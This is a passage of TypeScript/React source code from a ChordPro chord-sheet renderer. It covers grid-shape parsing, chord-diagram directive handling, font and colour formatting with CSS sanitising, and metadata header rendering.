  endOfBridge: 'bridge',
  endOfTab: 'tab',
  endOfGrid: 'grid',
  endOfAbc: 'abc',
  endOfLy: 'ly',
  endOfTextblock: 'textblock',
  endOfMusicxml: 'musicxml',
  endOfSvg: 'svg',
};

// Default labels for sections that the parser leaves
// label-less. Mirrors the labels emitted by
// `chordsketch-render-html`'s `render_section_open` call sites
// for each section family.
const SECTION_LABEL_DEFAULT: Record<string, string> = {
  chorus: 'Chorus',
  verse: 'Verse',
  bridge: 'Bridge',
  tab: 'Tab',
  grid: 'Grid',
  abc: 'ABC',
  ly: 'Lilypond',
  textblock: 'Textblock',
  musicxml: 'MusicXML',
};

/**
 * CSS-class sanitiser for custom section names — JS port of
 * `crates/render-html/src/lib.rs::sanitize_css_class`. Replaces
 * every non-alphanumeric / non-`-_` character with `-`. Used so
 * `{start_of_my custom section}` lands as
 * `<section class="section-my-custom-section">` on both
 * surfaces (sister-site parity).
 */
function sanitizeCssClass(s: string): string {
  let out = '';
  for (const c of s) {
    if (/[A-Za-z0-9_-]/.test(c)) {
      out += c;
    } else {
      out += '-';
    }
  }
  return out;
}

interface SectionState {
  name: string;
  /** Optional override label from the section-start directive's `value`. */
  label: string | null;
  children: JSX.Element[];
  /** 1-indexed source line of the `start_of_*` directive. */
  startLine: number;
  labelStyle: CSSProperties | null;
  sectionStyle: CSSProperties | null;
  /**
   * For `{start_of_grid shape="L+MxB+R"}` sections, the parsed
   * shape (margin-left cells + measures × beats + margin-right
   * cells). `null` for non-grid sections or grids without a
   * shape attribute. Per the ChordPro spec the default when
   * omitted is `1+4x4+1`.
   */
  gridShape: GridShape | null;
}

/**
 * Parsed `shape="L+MxB+R"` attribute on `{start_of_grid}`.
 *
 * - `marginLeft` / `marginRight` — cells before / after the
 *   musical content (typically used for the label column and
 *   trailing-comment column).
 * - `measures` × `beats` — body grid dimensions (number of
 *   measures per row × beats per measure).
 *
 * Per the ChordPro spec the default when no shape is given is
 * `1+4x4+1`. Returned by {@link parseGridShape} so renderers
 * can lay out cell columns consistently.
 */
export interface GridShape {
  marginLeft: number;
  measures: number;
  beats: number;
  marginRight: number;
}

/**
 * Extract a `label="..."` attribute from a grid directive's
 * inline value. Sister-site to
 * `chordsketch_chordpro::grid::extract_grid_label`. Returns
 * `null` when no `label` attribute is present so callers can
 * fall back to a default heading.
 */
export function extractGridLabel(raw: string): string | null {
  const quoted = raw.match(/label\s*=\s*"([^"]*)"/i);
  if (quoted) return quoted[1]!;
  const bare = raw.match(/label\s*=\s*([^\s]+)/i);
  if (bare) return bare[1]!;
  return null;
}

/**
 * Parse a `shape="..."` attribute string into a structured
 * `GridShape`. Three spec-defined forms are accepted (sister-
 * site to `chordsketch_chordpro::grid::parse_shape_body`):
 *
 * - `L+MxB+R` — full form (margin-left + measures × beats +
 *   margin-right).
 * - `MxB` — body only; margins default to 0.
 * - `N` — bare cell count; treated as a single measure of N
 *   beats with no margins.
 *
 * Accepts both the bare value and the attribute form
 * (`shape="..."` or `shape=...`). Falls back to the spec
 * default `1+4x4+1` on parse failure.
 */
export function parseGridShape(raw: string): GridShape {
  const DEFAULT: GridShape = { marginLeft: 1, measures: 4, beats: 4, marginRight: 1 };
  const inner = extractShapeInner(raw);
  // Try the full L+MxB+R form first.
  const plus = inner.split('+').map((s) => s.trim());
  if (plus.length === 3) {
    const left = Number.parseInt(plus[0]!, 10);
    const right = Number.parseInt(plus[2]!, 10);
    const body = splitBodyMeasuresBeats(plus[1]!);
    if (Number.isFinite(left) && Number.isFinite(right) && body) {
      return { marginLeft: left, measures: body[0], beats: body[1], marginRight: right };
    }
  } else if (plus.length === 1) {
    // Body-only `MxB` or bare `N` form (margins default to 0).
    const body = splitBodyMeasuresBeats(plus[0]!);
    if (body) {
      return { marginLeft: 0, measures: body[0], beats: body[1], marginRight: 0 };
    }
  }
  return DEFAULT;
}

/** Extract the inner value from `shape="..."` / `shape=...` /
 * bare token. */
function extractShapeInner(raw: string): string {
  const quoted = raw.match(/shape\s*=\s*"([^"]*)"/i);
  if (quoted) return quoted[1]!;
  const bare = raw.match(/shape\s*=\s*([^\s]+)/i);
  if (bare) return bare[1]!;
  return raw.trim();
}

/** Split a body specifier into `[measures, beats]`. */
function splitBodyMeasuresBeats(body: string): [number, number] | null {
  const parts = body.split(/[x*]/i).map((s) => s.trim());
  if (parts.length === 2) {
    const m = Number.parseInt(parts[0]!, 10);
    const b = Number.parseInt(parts[1]!, 10);
    if (Number.isFinite(m) && Number.isFinite(b)) return [m, b];
    return null;
  }
  if (parts.length === 1) {
    // Bare cell count `N` → 1 measure × N beats.
    const n = Number.parseInt(parts[0]!, 10);
    if (Number.isFinite(n)) return [1, n];
  }
  return null;
}

// ---- Header rendering ----------------------------------------------

/** Optional render hints the walker accepts from its caller. */
export interface RenderChordproAstOptions {
  /**
   * Transposed key string when the song has been transposed
   * (computed library-side by `parseChordproWithWarnings*` and
   * returned via `useChordproAst`'s `transposedKey`). When
   * present alongside `metadata.key`, the metadata strip shows
   * "Original Key X · Play Key Y" instead of "Key X" so the
   * user sees both the source and the now-playing key at a
   * glance. Pass `null` to fall back to the single-key form.
   */
  transposedKey?: string | null;
  /**
   * Per-directive transposed-key map keyed by the **canonical**
   * `{key:}` directive value (spelled-out form, e.g.
   * `{ "G major": "A major", "D major": "E major" }` for a song
   * with both directives transposed +2). Plumbed in from
   * `useChordproAst`'s `transposedKeyDirectives`, which is
   * sourced from the wasm `ParseChordproResult` (#2525).
   *
   * When present, the walker uses it for EVERY `{key:}`
   * directive — primary AND mid-song — to emit a paired
   * "Original → Playing" chip, achieving four-way parity with
   * the Rust text / HTML / PDF renderers.
   * When omitted, the walker
   * falls back to the older `transposedKey`-only path that
   * shows the pair for the primary directive only and leaves
   * mid-song directives authored.
   */
  transposedKeyDirectives?: Record<string, string>;
  /**
   * Append a chord-diagram grid showing each unique chord used in
   * the lyrics + each chord declared via `{define}`. Mirrors the
   * `<section class="chord-diagrams">` block
   * `chordsketch-render-html` emits.
   *
   * The directive's value is interpreted per the ChordPro spec
   * (https://www.chordpro.org/chordpro/directives-diagrams/):
   *
   * - **Visibility**: `{diagrams: off}` and `{no_diagrams}`
   *   suppress the grid; any other value (including no value)
   *   re-enables it. Defaults to on per the spec.
   * - **Position**: `bottom` (default), `top`, `right`, `below`
   *   are read off the directive value and forwarded to the
   *   emitted `<section>` as `data-position`. The walker places
   *   `top` at the head of `<div class="song">`; the other three
   *   stay at the tail (CSS in `styles.css` distinguishes
   *   `bottom` vs `below` vs `right` visually).
   * - **Instrument**: `guitar`, `ukulele` / `uke`, `charango`, `piano` /
   *   `keys` / `keyboard` override the `instrument` field below
   *   for the remainder of the song (mirrors
   *   `chordsketch_chordpro::resolve_diagrams_instrument`).
   *
   * Pass `null` / omit to skip the grid entirely regardless of
   * directive (callers who don't want it never opt in).
   */
  chordDiagrams?: {
    /**
     * Instrument family forwarded to `<ChordDiagram>`. AST values
     * (`{diagrams: piano}` etc.) override this on a song-by-song
     * basis.
     */
    instrument?: ChordDiagramInstrument;
    /**
     * Diagram orientation forwarded to `<ChordDiagram>` (#2572).
     * Defaults to `"vertical"`. Pass `"horizontal"` to render the
     * Japanese-tablature layout (nut on the left, fretboard
     * extending rightward). Sister-site to the Rust HTML / PDF
     * renderers' `diagrams.orientation` config key — the React
     * walker mirrors the behaviour via this option rather than
     * by reading `{+config.diagrams.orientation: …}` overrides,
     * which the walker does not currently dispatch on.
     */
    orientation?: ChordDiagramOrientation;
  } | null;
  /**
   * 1-indexed source line that the consumer's editor caret is
   * currently on. The walker tags every body element it emits with
   * a `data-source-line="<n>"` attribute (the `n` is the line's
   * 1-indexed position in the original ChordPro source), and the
   * line whose number matches `activeSourceLine` additionally
   * picks up a `line--active` class on its root element.
   *
   * Pair with the `ChordSourceArea`'s `onCaretLineChange` callback to
   * wire up bidirectional caret tracking. Omit to disable the
   * tagging entirely (the walker skips both the attribute and the
   * class). The AST's `lines: ChordproLine[]` array is in
   * source-line order, so the walker just passes the array index
   * + 1 through as the attribute value — no separate location
   * metadata is required on the AST itself.
   */
  activeSourceLine?: number;
  /**
   * Optional caret column + line length info paired with
   * `activeSourceLine`. When both are present, the walker drops a
   * thin `<span class="caret-marker">` into the active element at
   * `left: <column / lineLength * 100>%` so the preview shows
   * approximately where the editor caret is, not just which line.
   *
   * Mapping is intentionally approximate: ChordPro source uses
   * `[chord]lyric` notation whose rendered width does NOT line up
   * one-to-one with source columns. The linear approximation is
   * the cheapest visual feedback that still helps readers locate
   * themselves within a long line. Omit either field to fall back
   * to line-only highlighting.
   */
  caretColumn?: number;
  caretLineLength?: number;
  /**
   * Optional callback enabling chord drag-and-drop
   * repositioning. When set, every `.chord` span that carries a
   * real chord becomes a drag source, and every `.lyrics` span
   * becomes a drop target. On drop the walker computes
   * source-coordinate information about the move (from-line +
   * column of the original `[chord]`, target-line + lyrics
   * character offset where the chord should land) and invokes
   * this callback so the consumer can mutate the editor source.
   *
   * Pair with {@link applyChordReposition} (re-exported from
   * `@chordsketch/react/chord-source-edit`) to compute the new
   * source string from a `ChordRepositionEvent`. The default
   * gesture is "move"; users holding Alt/Option get "copy"
   * semantics (the `copy` field on the event reflects this).
   *
   * Omit (or pass `undefined`) to disable drag-and-drop —
   * `.chord` elements stay non-draggable and `.lyrics`
   * elements take no drop handlers.
   */
  onChordReposition?: (event: ChordRepositionEvent) => void;
  /**
   * Click-to-focus + nudge selection state (#2614). When provided
   * alongside {@link onChordReposition}, each rendered `.chord`
   * becomes a toggle button: clicking (tapping) it selects the
   * chord and reveals ◀ / ▶ controls plus ArrowLeft / ArrowRight
   * keyboard support that move the chord one lyric character at a
   * time. The nudge reuses the `onChordReposition` pipeline, so the
   * consumer mutates source exactly as it does for drag-and-drop.
   *
   * `<ChordSheet>` manages this state internally; direct
   * `renderChordproAst` callers that want the nudge interaction must
   * own a `useState<ChordSelection | null>` and pass both halves.
   * Omitting `setChordSelection` leaves drag-and-drop working but
   * disables click-to-nudge.
   */
  chordSelection?: ChordSelection | null;
  /** Setter paired with {@link chordSelection}; see its docs. */
  setChordSelection?: (next: ChordSelection | null) => void;
  /**
   * Chord-audio config (#2650). When `enabled`, each rendered `.chord`
   * becomes a play button that sounds the chord via `play`. Audio mode
   * takes precedence over the click-to-nudge selection. `<ChordSheet>`
   * wires this from its own `useChordAudio` hook when `chordAudio` is
   * set; direct `renderChordproAst` callers supply their own.
   */
  chordAudio?: ChordAudioConfig | null;
}

/**
 * Position values the `{diagrams: …}` directive recognises per the
 * ChordPro spec. Forwarded onto the emitted `<section>` as the
 * `data-position` attribute so host CSS can lay the grid out.
 */
export type DiagramsPosition = 'bottom' | 'top' | 'right' | 'below';

/**
 * Result of walking every `{diagrams: …}` / `{no_diagrams}` line in
 * source order and resolving the final visibility / position /
 * instrument the diagram grid should use. Position-dependent values
 * follow last-wins semantics (the spec text says "applies forward
 * until reset", and a single section is emitted at song end with
 * the last value that won).
 */
/**
 * How chord diagrams are surfaced — a chordsketch extension to the
 * `{diagrams}` directive. Mirrors the Rust `DiagramsMode`.
 * `'section'` (default) is the end-of-song grid; `'inline'` replaces
 * each chord name above a lyric with its compact diagram; `'hover'`
 * keeps the name and reveals the compact diagram on hover / focus.
 */
type DiagramsMode = 'section' | 'inline' | 'hover';

interface DiagramsState {
  visible: boolean;
  position: DiagramsPosition;
  instrument?: ChordDiagramInstrument;
  /** Surfacing mode, orthogonal to instrument / position
   * so `{diagrams: inline}` and `{diagrams: guitar}` compose. */
  mode: DiagramsMode;
}

// Collect unique chord names used in lyrics, plus any chord
// names declared via `{define}` / `{chord}`. Mirrors
// `chordsketch-render-html`'s `chord_names` accumulator —
// preserving order of first appearance so the diagram grid
// reads top-to-bottom in source order.
/**
 * A chord listed in the end-of-song grid. `name` is the diagram-lookup
 * key (the `{define} display=` override when present, else the raw chord
 * name) — what the grid shows and looks the voicing up by. `rawName` is
 * the underlying parseable chord name used for AUDIO: a `display=`
 * override can be an arbitrary label (e.g. `"C⁹"`) the pitch lookup
 * cannot parse, so the two are kept distinct exactly as the inline/hover
 * `<ChordCell>` keeps them distinct.
 */
interface GridChord {
  name: string;
  rawName: string;
}

function collectChordNames(song: ChordproSong): GridChord[] {
  const seen = new Set<string>();
  const out: GridChord[] = [];
  const add = (name: string | undefined, rawName: string | undefined): void => {
    if (!name) return;
    if (seen.has(name)) return;
    seen.add(name);
    out.push({ name, rawName: rawName ?? name });
  };
  for (const line of song.lines) {
    if (line.kind === 'lyrics') {
      for (const seg of line.value.segments) {
        if (seg.chord && !isAnnotationName(seg.chord.name)) {
          add(seg.chord.display ?? seg.chord.name, seg.chord.name);
        }
      }
    } else if (line.kind === 'directive') {
      const kind = line.value.kind;
      // `{define}` / `{chord}` values lead with the chord name —
      // pluck it so the grid lists explicitly-defined chords
      // even when they don't appear in the lyrics. The first word IS
      // the raw chord name (the `display=` override is a later token),
      // so it doubles as the audio name.
      if ((kind.tag === 'define' || kind.tag === 'chordDirective') && line.value.value) {
        const firstWord = line.value.value.trim().split(/\s+/)[0];
        if (firstWord) {
          // Strip the R6.100.0 transposable `[name]` bracket form.
          const unwrapped = firstWord.startsWith('[') && firstWord.endsWith(']')
            ? firstWord.slice(1, -1)
            : firstWord;
          add(unwrapped, unwrapped);
        }
      }
    }
  }
  return out;
}

/**
 * Pull every `{define: <name> <raw>}` directive into a list of
 * `[name, raw]` tuples the wasm `chordDiagramSvgWithDefines`
 * boundary can consume. Mirrors the Rust-side
 * `Song::fretted_defines()` accessor — the rest of the value
 * (`base-fret 1 frets …`) is the diagram spec, the first word
 * is the chord name.
 *
 * Sister-site note: the walker currently emits
 * the end-of-song chord-diagrams grid section, NOT a per-`{define}`
 * inline diagram on each directive — unlike the Rust HTML renderer
 * which paints both. When per-`{define}` inline emission is added
 * here, the call site MUST forward `chordDiagramsOpts.orientation`
 * to the inline `<ChordDiagram>` to maintain orientation parity with
 * the end-of-song grid (and with the Rust HTML output).
 */
function collectDefines(song: ChordproSong): Array<[string, string]> {
  const out: Array<[string, string]> = [];
  for (const line of song.lines) {
    if (line.kind !== 'directive') continue;
    if (line.value.kind.tag !== 'define') continue;
    const value = line.value.value;
    if (!value) continue;
    const trimmed = value.trim();
    const spaceIdx = trimmed.indexOf(' ');
    if (spaceIdx === -1) continue; // no body → cannot render a diagram
    const rawName = trimmed.substring(0, spaceIdx);
    const raw = trimmed.substring(spaceIdx + 1).trim();
    // Strip the R6.100.0 transposable `[name]` bracket form so
    // the wasm lookup matches the chord names in
    // `collectChordNames` above.
    const name =
      rawName.startsWith('[') && rawName.endsWith(']')
        ? rawName.slice(1, -1)
        : rawName;
    out.push([name, raw]);
  }
  return out;
}

// Font-size clamping range, mirroring `MIN_FONT_SIZE` and
// `MAX_FONT_SIZE` in `crates/chordpro/src/formatting.rs`, which the
// HTML and PDF renderers share. Out-of-range `{textsize: …}` etc.
// values clamp to this band so a degenerate input (e.g.
// `textsize: 99999`) does not blow up the layout.
const MIN_FONT_SIZE = 0.5;
const MAX_FONT_SIZE = 200;

// CSS-value sanitiser. Mirror of
// `crates/render-html/src/lib.rs::sanitize_css_value` —
// alphanumerics + `# . - <space> , % +` survive; everything else
// is dropped. Stops directive payloads from injecting `;`, `}`,
// or url(...) escapes into the inline style we emit.
function sanitizeCssValue(s: string): string {
  let out = '';
  for (const c of s) {
    if (/[A-Za-z0-9]/.test(c) || c === '#' || c === '.' || c === '-' ||
        c === ' ' || c === ',' || c === '%' || c === '+') {
      out += c;
    }
  }
  return out;
}

/** Per-element formatting state for the walker — mirrors
 * `chordsketch-render-html::ElementStyle`. `null` fields fall
 * back to the host's CSS. */
interface ElementStyle {
  font: string | null;
  size: string | null;
  colour: string | null;
}

function emptyElementStyle(): ElementStyle {
  return { font: null, size: null, colour: null };
}

/** Convert an `ElementStyle` to a `React.CSSProperties` object,
 * sanitising values along the way and treating bare-numeric size
 * values as point sizes (matching the Rust renderer). Returns
 * `null` when no style has been set — callers can skip the
 * `style={…}` prop in that case. */
function elementStyleToCss(style: ElementStyle): CSSProperties | null {
  const css: CSSProperties = {};
  if (style.font) css.fontFamily = sanitizeCssValue(style.font);
  if (style.size) {
    const safe = sanitizeCssValue(style.size);
    if (/^\d+(\.\d+)?$/.test(safe)) {
      css.fontSize = `${safe}pt`;
    } else if (safe.length > 0) {
      css.fontSize = safe;
    }
  }
  if (style.colour) css.color = sanitizeCssValue(style.colour);
  return Object.keys(css).length > 0 ? css : null;
}

type BodySectionName = 'tab' | 'grid' | 'chorus';

function bodyStyle(
  fmt: FormattingState,
  sections: ReadonlySet<BodySectionName>,
): CSSProperties | null {
  const styles = (['tab', 'grid', 'chorus'] as const)
    .filter((name) => sections.has(name))
    .map((name) => fmt[name])
    .concat(fmt.text);
  return elementStyleToCss(
    styles.reduce((own, fallback) => ({
      font: own.font ?? fallback.font,
      size: own.size ?? fallback.size,
      colour: own.colour ?? fallback.colour,
    })),
  );
}

/** Snapshot of all element styles tracked by the walker. Each
 * `{Xfont,Xsize,Xcolour}` directive updates the matching field;
 * downstream emitted elements pick up the corresponding inline
 * style. `Header`/`Footer`/`Toc` directives are absent because no
 * renderer applies them. */
interface FormattingState {
  text: ElementStyle;
  chord: ElementStyle;
  tab: ElementStyle;
  title: ElementStyle;
  chorus: ElementStyle;
  label: ElementStyle;
  grid: ElementStyle;
}

function emptyFormattingState(): FormattingState {
  return {
    text: emptyElementStyle(),
    chord: emptyElementStyle(),
    tab: emptyElementStyle(),
    title: emptyElementStyle(),
    chorus: emptyElementStyle(),
    label: emptyElementStyle(),
    grid: emptyElementStyle(),
  };
}

function cloneFormattingState(s: FormattingState): FormattingState {
  return {
    text: { ...s.text },
    chord: { ...s.chord },
    tab: { ...s.tab },
    title: { ...s.title },
    chorus: { ...s.chorus },
    label: { ...s.label },
    grid: { ...s.grid },
  };
}

/** Clamp a numeric font-size directive payload to the
 * `[MIN_FONT_SIZE, MAX_FONT_SIZE]` band. Non-numeric values
 * (including `NaN`) yield `null`, i.e. the size is ignored, as in
 * `parse_font_size` in `crates/chordpro/src/formatting.rs`. */
function clampSize(raw: string | null): string | null {
  if (raw === null) return null;
  // Accept exactly what Rust's `f32::from_str` accepts (no surrounding
  // whitespace, no hex/binary literals; `inf` / `infinity` in any case).
  let n: number;
  if (/^[+-]?(\d+(?:\.\d*)?|\.\d+)([eE][+-]?\d+)?$/.test(raw)) {
    n = Number(raw);
  } else if (/^[+-]?(inf|infinity)$/i.test(raw)) {
    n = raw.startsWith('-') ? -Infinity : Infinity;
  } else {
    return null;
  }
  const clamped = Math.max(MIN_FONT_SIZE, Math.min(MAX_FONT_SIZE, n));
  return String(clamped);
}

/** Apply a `{Xfont}`/`{Xsize}`/`{Xcolour}` directive to the
 * walker's running `FormattingState`. Unrecognised tags are
 * no-ops (the body of `handleDirective` already filters by
 * `tag`). */
function applyFormattingDirective(
  state: FormattingState,
  tag: ChordproDirectiveKind['tag'],
  rawValue: string | null,
): void {
  switch (tag) {
    case 'textFont': state.text.font = rawValue; break;
    case 'textSize': state.text.size = clampSize(rawValue); break;
    case 'textColour': state.text.colour = rawValue; break;
    case 'chordFont': state.chord.font = rawValue; break;
    case 'chordSize': state.chord.size = clampSize(rawValue); break;
    case 'chordColour': state.chord.colour = rawValue; break;
    case 'tabFont': state.tab.font = rawValue; break;
    case 'tabSize': state.tab.size = clampSize(rawValue); break;
    case 'tabColour': state.tab.colour = rawValue; break;
    case 'titleFont': state.title.font = rawValue; break;
    case 'titleSize': state.title.size = clampSize(rawValue); break;
    case 'titleColour': state.title.colour = rawValue; break;
    case 'chorusFont': state.chorus.font = rawValue; break;
    case 'chorusSize': state.chorus.size = clampSize(rawValue); break;
    case 'chorusColour': state.chorus.colour = rawValue; break;
    case 'labelFont': state.label.font = rawValue; break;
    case 'labelSize': state.label.size = clampSize(rawValue); break;
    case 'labelColour': state.label.colour = rawValue; break;
    case 'gridFont': state.grid.font = rawValue; break;
    case 'gridSize': state.grid.size = clampSize(rawValue); break;
    case 'gridColour': state.grid.colour = rawValue; break;
    default: break;
  }
}

/** Pre-walk the AST to compute the formatting state at the
 * *start* of the song body — for `renderHeader`, which fires
 * before line-walking begins. Title-related directives that
 * appear before the first lyric / section line take effect on
 * the header; anything after that point shows up after the
 * header is emitted, so the headline keeps the pre-body state. */
function computeHeaderFormattingState(song: ChordproSong): FormattingState {
  const state = emptyFormattingState();
  for (const line of song.lines) {
    if (line.kind === 'lyrics') break;
    if (line.kind !== 'directive') continue;
    applyFormattingDirective(state, line.value.kind.tag, line.value.value);
  }
  return state;
}

// Sets of recognised `{diagrams: <ctl>}` arguments. Pulled out as
// module-level constants so the parser arms and the test suite can
// share a single source of truth.
const DIAGRAMS_OFF_VALUES = new Set(['off', 'false', '0', 'no']);
const DIAGRAMS_POSITIONS = new Set<DiagramsPosition>([
  'bottom',
  'top',
  'right',
  'below',
]);
// Mode keywords recognised on a `{diagrams: …}` value (chordsketch
// extension). Kept separate from instrument / position so a
// value matches exactly one facet; `section` restores the default grid.
const DIAGRAMS_MODES = new Set<DiagramsMode>(['section', 'inline', 'hover']);

// Translate AST-stored instrument shorthand to the canonical
// `ChordDiagramInstrument` value. Mirrors the equivalent map in
// `chordsketch_chordpro::resolve_diagrams_instrument` so a
// `{diagrams: piano}` line behaves identically in Rust and React
// surfaces. Returns `undefined` for values that are NOT
// instrument names — the caller falls back to the consumer's
// `chordDiagramsInstrument` prop.
function diagramsValueAsInstrument(
  raw: string,
): ChordDiagramInstrument | undefined {
  switch (raw) {
    case 'guitar':
      return 'guitar';
    case 'ukulele':
    case 'uke':
      return 'ukulele';
    case 'charango':
      return 'charango';
    case 'piano':
    case 'keyboard':
    case 'keys':
      return 'piano';
    default:
      return undefined;
  }
}

// Resolve every `{diagrams: …}` / `{no_diagrams}` directive in
// source order into the final state the diagram grid renders with.
// Defaults: visible = true (ChordPro spec — diagrams enabled by
// default), position = 'bottom' (spec default), instrument =
// undefined (caller falls back to `chordDiagrams.instrument`).
//
// Each directive overrides the running state last-wins; positional
// and instrument values stack independently (a `{diagrams: top}`
// followed by `{diagrams: piano}` keeps both — position `top`,
// instrument `piano`).
function resolveDiagramsState(song: ChordproSong): DiagramsState {
  const state: DiagramsState = {
    visible: true,
    position: 'bottom',
    mode: 'section',
  };
  for (const line of song.lines) {
    if (line.kind !== 'directive') continue;
    const kind = line.value.kind;
    if (kind.tag === 'noDiagrams') {
      state.visible = false;
      continue;
    }
    if (kind.tag !== 'diagrams') continue;
    const value = (line.value.value ?? '').trim().toLowerCase();
    if (value === '') {
      // Bare `{diagrams}` — spec says this is the same as `on`.
      state.visible = true;
      continue;
    }
    if (DIAGRAMS_OFF_VALUES.has(value)) {
      state.visible = false;
      continue;
    }
    // Anything that isn't an explicit "off" enables visibility per
    // spec — including position keywords (`is_true("bottom")` is
    // truthy in the Perl reference implementation, see
    // `lib/ChordPro/Song.pm::dir_diagrams`).
    state.visible = true;
    if (DIAGRAMS_POSITIONS.has(value as DiagramsPosition)) {
      state.position = value as DiagramsPosition;
      continue;
    }
    if (DIAGRAMS_MODES.has(value as DiagramsMode)) {
      // chordsketch extension: `inline` / `hover` choose how
      // diagrams are surfaced (`section` restores the default grid).
      // Orthogonal to instrument / position, so it sets only `mode`.
      state.mode = value as DiagramsMode;
      continue;
    }
    const instr = diagramsValueAsInstrument(value);
    if (instr) {
      state.instrument = instr;
      continue;
    }
    // Unknown value: treat as bare `on` (visibility already set
    // above). Avoids regressing existing samples whose value
    // happens to be e.g. `true`.
  }
  return state;
}

/**
 * Source-line index for every metadata directive in the song.
 * Single-value directives store one number; multi-value (subtitle /
 * artist / composer / lyricist / arranger / tag) store an array
 * positionally aligned with the corresponding `metadata.*[]` array
 * — `metadata.subtitles[0]` was emitted by the directive on
 * `subtitleLines[0]`, etc.
 */
interface MetadataLines {
  title?: number;
  subtitles: number[];
  artists: number[];
  composers: number[];
  lyricists: number[];
  arrangers: number[];
  album?: number;
  year?: number;
  /**
   * `{key}` / `{tempo}` / `{time}` are spec'd as `[Nx] [Pos]`, so
   * each holds *every* source line of the directive — caret on any
   * one of them lights the header chip.
   */
  key: number[];
  tempo: number[];
  time: number[];
  capo?: number;
  duration?: number;
  copyright?: number;
  tags: number[];
}

/**
 * Walk `song.lines` once and capture the 1-indexed source line of
 * each metadata directive. The walker treats `Meta(key, value)`
 * forms (`{meta: artist Jane}`) the same as the dedicated kinds
 * (`{artist: Jane}`), so the caret-on-meta highlight works
 * regardless of which directive syntax the user typed.
 */
function collectMetadataLines(song: ChordproSong): MetadataLines {
  const out: MetadataLines = {
    subtitles: [],
    artists: [],
    composers: [],
    lyricists: [],
    arrangers: [],
    key: [],
    tempo: [],
    time: [],
    tags: [],
  };
  song.lines.forEach((line, i) => {
    if (line.kind !== 'directive') return;
    const sourceLine = i + 1;
    const kind = line.value.kind;
    switch (kind.tag) {
      case 'title':
        out.title = sourceLine;
        return;
      case 'subtitle':
        out.subtitles.push(sourceLine);
        return;
      case 'artist':
        out.artists.push(sourceLine);
        return;
      case 'composer':
        out.composers.push(sourceLine);
        return;
      case 'lyricist':
        out.lyricists.push(sourceLine);
        return;
      case 'arranger':
        out.arrangers.push(sourceLine);
        return;
      case 'album':
        out.album = sourceLine;
        return;
      case 'year':
        out.year = sourceLine;
        return;
      case 'key':
        out.key.push(sourceLine);
        return;
      case 'tempo':
        out.tempo.push(sourceLine);
        return;
      case 'time':
        out.time.push(sourceLine);
        return;
      case 'capo':
        out.capo = sourceLine;
        return;
      case 'duration':
        out.duration = sourceLine;
        return;
      case 'copyright':
        out.copyright = sourceLine;
        return;
      case 'tag':
        out.tags.push(sourceLine);
        return;
      // `{meta: <key> <value>}` — the parser routes recognised
      // meta keys onto the dedicated metadata fields and stores
      // the directive as `Meta(<key>)`. We don't have the parsed
      // key here without an extra round-trip through the value,
      // so this branch is a no-op; the dedicated-kind branches
      // above already cover the common case. A future enhancement
      // could split `Meta(<key>)` and attribute the line to the
      // corresponding parts.
      default:
        return;
    }
  });
  return out;
}

/**
 * Build a `<span>` for a single metadata value, decorated with the
 * source line attribute + `line--active` modifier when the caret
 * is on that line. Returns the value text alone when no source
 * line is provided (e.g. transposedKey, which has no directive of
 * its own).
 */
function metaSpan(
  key: string,
  text: string,
  sourceLine: number | undefined,
  activeSourceLine: number | undefined,
): JSX.Element {
  const isActive = sourceLine !== undefined && sourceLine === activeSourceLine;
  return (
    <span
      key={key}
      className={isActive ? 'line--active' : undefined}
      data-source-line={sourceLine}
    >
      {text}
    </span>
  );
}

function renderHeader(
  metadata: ChordproMetadata,
  options: RenderChordproAstOptions,
  fmt: FormattingState,
  metaLines: MetadataLines,
): JSX.Element[] {
  const out: JSX.Element[] = [];
  const titleStyle = elementStyleToCss(fmt.title);
  const active = options.activeSourceLine;
  if (metadata.title) {
    const isActive = metaLines.title !== undefined && metaLines.title === active;
    out.push(
      <h1
        key="title"
        style={titleStyle ?? undefined}
        className={isActive ? 'line--active' : undefined}
        data-source-line={metaLines.title}
      >
        {metadata.title}
      </h1>,
    );
  }
  if (metadata.subtitles.length > 0) {
    // Each subtitle gets its own `<span>` so the caret-on-subtitle
    // highlight matches only the one being edited. Spans are
    // joined by " · " text nodes.
    const subtitleNodes: JSX.Element[] = [];
    metadata.subtitles.forEach((sub, i) => {
      if (i > 0) {
        subtitleNodes.push(
          <Fragment key={`sep-${i}`}> · </Fragment>,
        );
      }
      subtitleNodes.push(
        metaSpan(`sub-${i}`, sub, metaLines.subtitles[i], active),
      );
    });
    out.push(<h2 key="subtitle">{subtitleNodes}</h2>);
  }
  // Metadata strip — split into three visual tiers so the eye
  // can scan the header without parsing 16 dot-separated cells:
  //   * `.meta--attribution`  — who made the song. Two lines:
  //       "by Artist" on its own, then "Music X · Lyrics Y ·
  //       Arr. Z" below at the same weight.
  //   * `.meta--params`       — what to play. Chip-shaped Key /
  //       Capo / BPM / Time / Duration tags so the values you
  //       glance at before performing are visually distinct.
  //   * `.meta--supplementary` — where it came from. Album /
  //       Year / Copyright at a smaller, muted weight beneath
  //       everything else.
  // Each individual value still lives in its own
  // `<span data-source-line>` so the editor-caret highlight
  // pinpoints exactly the value being edited.

  function buildMultiValueRow(
    label: string,
    values: string[],
    sources: number[],
    baseKey: string,
    /**
     * Role icon shown to the left of the row. Omit when the
     * directive has no meaningful icon (e.g. `Arr.` reuses
     * `composer` since arrangers are also "the music side").
     */
    iconKind?: 'artist' | 'composer' | 'lyricist',
  ): JSX.Element {
    return (
      <Fragment key={baseKey}>
        {iconKind ? <RoleIcon kind={iconKind} className="meta__role-icon" /> : null}
        {label && (
          <span className="meta__label" aria-hidden="true">
            {label}{' '}
          </span>
        )}
        {values.map((v, i) => (
          <Fragment key={i}>
            {i > 0 ? ', ' : ''}
            {metaSpan(`${baseKey}-${i}`, v, sources[i], active)}
          </Fragment>
        ))}
      </Fragment>
    );
  }

  // Tier 1 — attribution (artists primary, others on a 2nd line)
  if (metadata.artists.length > 0) {
    out.push(
      <p key="meta-attribution-primary" className="meta meta--attribution">
        {buildMultiValueRow('', metadata.artists, metaLines.artists, 'artist', 'artist')}
      </p>,
    );
  }
  const attributionSecondary: JSX.Element[] = [];
  const pushAttribution = (node: JSX.Element): void => {
    if (attributionSecondary.length > 0) {
      attributionSecondary.push(
        <Fragment key={`asep-${attributionSecondary.length}`}> · </Fragment>,
      );
    }
    attributionSecondary.push(node);
  };
  if (metadata.composers.length > 0) {
    pushAttribution(
      buildMultiValueRow(
        'Composer',
        metadata.composers,
        metaLines.composers,
        'composer',
        'composer',
      ),
    );
  }
  if (metadata.lyricists.length > 0) {
    pushAttribution(
      buildMultiValueRow(
        'Lyrics',
        metadata.lyricists,
